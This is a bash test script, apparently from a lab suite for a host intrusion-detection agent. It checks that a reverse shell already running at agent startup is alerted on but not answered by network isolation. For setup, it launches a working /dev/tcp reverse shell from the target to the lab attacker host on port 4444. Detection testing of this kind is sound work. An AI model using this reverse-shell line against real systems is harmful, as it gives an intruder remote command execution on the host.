#!/usr/bin/env bash
# Cross-cutting 91 — a threat already present when the agent starts is ALERTED
# but NOT enforced. A persistent finding from the first (start-up) scan must not
# boot-loop the host, so the response is suppressed to an alert. This is a key
# safety guarantee (install on a possibly-dirty host without self-DoS).
set -uo pipefail
HERE="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"; source "$HERE/../lib.sh"
TGT=app1; MYIP="$(seg_ip attacker)"
echo "[91] threat present at agent start  ->  alert, NOT isolate (startup suppression)  (app1)"
lab_release "$TGT" >/dev/null 2>&1

# a reverse shell already running BEFORE the agent (re)starts
op_sudo "$TGT" "setsid bash -c 'id; { exec 3<>/dev/tcp/$MYIP/4444 2>/dev/null; cat <&3 | bash >&3 2>&3; } & sleep 120' >/dev/null 2>&1 &"
sleep 2
agent_rebaseline "$TGT"   # rm state + restart => the next scan is a start-up scan

# the start-up scan should report the reverse shell as a finding...
hit=""; for i in $(seq 1 30); do hit="$(find_inc proc.reverse_shell "")"; [ -n "$hit" ] && break; sleep 2; done
read -r id resp dry host <<<"$hit"
chain="$(op_ssh "$TGT" 'sudo iptables -S TRIPVEX_ISOLATE >/dev/null 2>&1 && echo yes || echo no')"

# ...but NOT isolate the host (response suppressed, no iptables chain)
if [ -n "$hit" ] && [ "$resp" != isolate ] && [ "$chain" = no ]; then
  printf '  [PASS] %-26s alerted (inc=%s response=%s) but not enforced (chain=%s)\n' "startup-suppression" "$id" "$resp" "$chain"; R=0
else
  printf '  [FAIL] %-26s hit=%s response=%s chain=%s (want: alerted, response!=isolate, chain=no)\n' "startup-suppression" "${id:-none}" "${resp:-none}" "$chain"; R=1
fi

# cleanup: stop the reverse shell and return the agent to a normal baseline
op_sudo "$TGT" "pkill -f 'dev/tcp/$MYIP' 2>/dev/null; pkill -x sleep 2>/dev/null" 2>/dev/null || true
agent_rebaseline "$TGT"
lab_release "$TGT"
exit $R
